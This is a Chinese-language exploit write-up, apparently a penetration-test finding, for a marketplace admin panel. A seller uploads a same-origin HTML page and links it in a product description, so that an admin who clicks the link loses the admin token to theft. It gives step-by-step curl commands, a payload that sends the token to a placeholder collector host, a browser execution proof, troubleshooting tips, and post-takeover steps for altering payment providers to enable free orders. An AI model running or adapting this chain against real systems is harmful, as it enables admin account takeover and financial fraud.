# 卖家可写 description → Admin product_change diff 渲染器放行 `<a href>` → 同源 /static text/html → 管理员点开即执行脚本窃 admin token

## 一、适用面 / 原理
Admin SPA 把审批工单的 `previous` / `next` 两个字段值都送进同一个富文本渲染组件；该组件判定"含标签"后调用：

```js
DOMPurify.sanitize(html, {
  ALLOWED_TAGS: ["p","br","strong","em","u","s","h2","h3","ul","ol","li","blockquote","a","img"],
  ALLOWED_ATTR: ["href","target","rel","src","alt"]
})
```
然后 `dangerouslySetInnerHTML`。

**缺陷点**：没有传 `ALLOWED_URI_REGEXP`，落 DOMPurify 默认正则
`/^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp|matrix):|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i`
→ `http` / `https` 被显式放行；全文件零业务 `.addHook(`、无 `ADD_ATTR` 覆盖。
⇒ **`<a href="https://...">` 原样存活**，并被样式类 `[&_a]:underline` + `text-ui-fg-interactive` 渲染成蓝色可点击锚点。

写入侧（同一 `description` 字段）的服务端 sanitize-html 白名单同样含 `a` / `["href","target","rel"]` / `http(s)`，只额外追加 `target="_blank" rel="noopener noreferrer nofollow"`，**href 逐字保留**。

叠加"卖家可上传任意类型到同源匿名可读 `/static/`"，即成链：
卖家写链接 → 管理员打开工单（无需审批通过）→ 同源静态页执行任意 JS → 读 `localStorage['mercur_admin_auth_token']` → 外带。

## 二、前置条件
- 官方 seller 身份（可零成本自注册：`POST /auth/member/emailpass/register` → 登录 → `POST /vendor/sellers`）
- 一个归属该 seller 的自有 product id（先 `POST /vendor/products` 建草稿；官方商品常已有活跃变更，会 400 not_allowed）
- 上传半环：`POST /vendor/uploads` 可写 `.html`，落盘 `/static/{13位毫秒时间戳}-{basename}`，匿名 GET 返回 `content-type: text/html` 且无 `Content-Disposition`
- 受害者前置：管理员在 `/dashboard/` 打开该商品的 product_change 工单并点击链接（人工/社工步）
- 信道注意：直连 `api.<domain>` 可能恒 403（nginx 146B），需走平台代理并带 Basic 认证；Chromium 需另起本地 CONNECT 转发器注入 Proxy-Authorization

## 三、步骤 1：把武器页写到同源静态目录
```bash
curl -sk --noproxy '*' -X POST "https://api.<domain>/vendor/uploads" \
  -H "Authorization: Bearer <SELLER_TOKEN>" \
  -H "x-seller-id: <SELLER_ID>" \
  -F "files=@zzlink.html;type=text/html"

# 200
# {"files":[{"id":"<13位ms>-zzlink.html",
#           "url":"https://api.<domain>/static/<13位ms>-zzlink.html"}]}
```
先上传惰性页（`<!doctype html><title>zzlink</title>`，36B，零脚本零外带）证明通道，再做读回判据。
武器页内容（取值键名以 admin bundle 为准）：
```html
<script>new Image().src='https://<COLLECTOR>/?t='+localStorage['mercur_admin_auth_token']</script>
```

## 四、步骤 2：把链接写进自有商品的 description
```bash
curl -sk --noproxy '*' -X POST "https://api.<domain>/vendor/products/<OWN_PRODUCT_ID>" \
  -H "Authorization: Bearer <SELLER_TOKEN>" \
  -H "x-seller-id: <SELLER_ID>" \
  -H 'Content-Type: application/json' \
  --data-binary '{"description":"<p>zz</p><a href=\"https://api.<domain>/static/<13位ms>-zzlink.html\">zzlink</a>"}'
```
实测回显（202 / 1118B）：
```json
{"product_change":{"id":"prodch_...","status":"pending","created_by":"<SELLER_ID>",
 "actions":[{"action":"UPDATE","details":{"field":"description",
   "value":"<a href=\"https://api.<domain>/static/<13位ms>-zzlink.html\" rel=\"noopener noreferrer nofollow\" target=\"_blank\">zz</a>",
   "previous_value":"probe"}}]}}
```
**关键：不需要审批通过** —— `description` 在 `DIFFABLE_FIELDS` 内，提交即生成待审工单，管理员打开工单即渲染。

## 五、步骤 3：读回确认原样落库（本链成立与否的唯一快速判据）
```bash
curl -sk --noproxy '*' "https://api.<domain>/vendor/products/<OWN_PRODUCT_ID>/preview" \
  -H "Authorization: Bearer <SELLER_TOKEN>" -H "x-seller-id: <SELLER_ID>"
```
判据：`description` 中 `<a href="https://api.<domain>/static/<13位ms>-zzlink.html"` **逐字存在**（只多了 `target="_blank" rel="noopener noreferrer nofollow"`）。
实测断言：`'<a href="https://api.<domain>/static/...' in value` = True；`'&lt;' in value` = False；`'&quot;' in value` = False。
若被剥离/转义 → 本跳不成立，链断。

## 六、步骤 4：运行时决定性证明（内联脚本真执行）
```bash
printf '%s' '<!doctype html><title>zzbase</title><script>document.title="zzexec"</script>' > zzexec.html   # 76B
curl -sk --noproxy '*' -X POST "https://api.<domain>/vendor/uploads" ... -F "files=@zzexec.html;type=text/html"
# → /static/1794417883077-zzexec.html，200 / 76B，头同样只有 content-type: text/html

chromium-browser --headless=new --no-sandbox --ignore-certificate-errors \
  --virtual-time-budget=5000 --export-dom \
  --proxy-server=http://127.0.0.1:18081 \
  https://api.<domain>/static/<13位ms>-zzexec.html
# DOM 输出：<title>zzexec</title>（原 <title>zzbase</title>）
```
⇒ `/static` 的 HTML 在 Admin 同源（scheme/host/port 全同）上真实执行内联 JS，等价于可读同源 `localStorage['mercur_admin_auth_token']`。
（Chromium 不读 env 代理的 Basic 凭据，需本地 CONNECT 转发器把 `Proxy-Authorization` 注入后转给平台代理，否则报 `ERR_CERT_AUTHORITY_INVALID` / `handshake -202`。）

## 七、为什么这条成立（三个预设"可能会拦"的分支全部反向）
| 可能的防线 | 实际 |
|---|---|
| `ALLOWED_URI_REGEXP` 收紧到无 http(s) | 未传 → 落默认正则，`(f|ht)tps?` 显式放行 |
| `ADD_ATTR` 把 href 去掉 | 未覆盖；`href` 在 `ALLOWED_ATTR` 内 |
| `addHook` 对链接做二次处理 | 全文件零业务 `.addHook(` 调用 |
| 服务端 sanitize-html 剥 href | 不剥，只追加 target/rel |
| 需审批通过才展示 | 不需要，PENDING/CHANGE_REQUESTED 即渲染 |
| `/static` 有 CSP/XCTO/attachment | 实测全无（仅 x-robots-tag: noindex, nofollow） |

## 八、阴性对照（做不到就别下结论）
1. 换一个不含标签的纯文本 description → 走纯文本分支，无 DOM 注入
2. 把 `href` 改成 `javascript:` / `data:` → 应被默认正则拦，以此证明"拦得住别的，只是 http(s) 被有意放行"
3. 换到卖家侧 `/seller/` 打开同一描述 → 若能执行但 admin 侧不能，说明只影响卖家自身，无权限边界提升价值
4. 匿名 GET 该 `/static/` URL → 若是 `text/plain` 或带 `Content-Disposition: attachment`，脚本不执行，链断
5. `/seller/`、`/dashboard/` 与 `/static/` 不同 origin → 读不到 admin localStorage，链断
6. 随机路径 / 未知商品 → 应 404，排除 catch-all 演示页

## 九、失败常见原因
- 上传字段名不是 `files` → 400 `{"type":"invalid_data"}`；用 `file` → 500
- `400 {"type":"not_allowed","message":"There is already an active update request for this product..."}` → 该商品已有 pending 变更（单商品同时仅一条活跃变更，不是权限问题），换自建草稿商品
- 商品 404 not_found → id 已不存在，重新 `POST /vendor/products`
- 落了 `/static/` 但回读是 `text/plain` / 带 attachment → 无脚本执行面
- product 更新走的不是 change-request 流程（直接落库且不展示 diff）→ 需要找真正会展示 diff 的字段
- description 做了 markdown→HTML 二次处理把 `<a>` 转义 → 读回会看到 `&lt;a`
- 静态页本身同源、内联脚本在其中，普通 `script-src 'self'` 拦不住；若确有 `unsafe-inline` 限制，改用外链同源 js
- token 在 HttpOnly cookie 而非 localStorage → 改打接口调用链（如 region 写入）而非读 localStorage
- 直连 403 nginx 146B → 走平台代理；裸 `--proxy` 无认证 407 → 需带 Basic

## 十、影响上限（这条链为什么值 high）
拿到 admin token 后可读写 region 配置：`POST /admin/regions/<id>`（契约 `{name,countries,currency_code,payment_providers,automatic_taxes,is_tax_inclusive}`，`payment_providers` 数组 min(1)）。
把 `payment_providers` 从空写成 `["pp_system_default"]` / `["pp_shopify_shopify"]` 后，主站建单时那句恒定 `"This payment method is not available."`（112B）消失 —— 这是此前所有 0 元建单尝试的唯一结构性闸门。
旁证：`/admin/feature-flags` 匿名 200 且 `rbac=false`，拿到 Admin actor 即全权（可铸 credit code / 发码 / 建单）。

## 十一、复现状态（如实标注）
- **已实测（四跳全绿，finding_id=2145）**：`POST /vendor/uploads` → `/static/{ts}-x.html` 匿名 200 `text/html` 无 CSP/XCTO/Content-Disposition；写 description → 202 pending 工单 href 逐字保留；`/vendor/products/{id}/preview` 读回字节一致；Chromium headless 打开静态页，title 由 zzbase 变 zzexec（同源内联 JS 真执行）
- **已逐字读盘确认**：Admin bundle 内 `ALLOWED_TAGS` / `ALLOWED_ATTR` / `sanitize()` 调用 / 默认 URI 正则 / 零 `addHook`；服务端 `sanitize-rich-text.ts` 白名单与单测断言；`DIFFABLE_FIELDS` 含 `description`
- **未实测的最后一跳**：未诱导真实管理员打开工单，故未取得真实 Admin token（也未读取/未外带任何 token）。按最小必要纪律不投递获取型 payload；该跳是「管理员点开审批工单」的流程性条件，非技术阻断
- 副作用控制：只改自建 draft 商品；/static 留 2 个标记页（一个惰性、一个仅改自身 title、零外带）；未改价格/库存

## 十二、复现顺序建议
先做步骤 1 + 步骤 3 的「读回判据」（1 分钟、零副作用），通过后再上步骤 4 的浏览器证明，最后才谈人工步。不要跳过读回判据直接找管理员。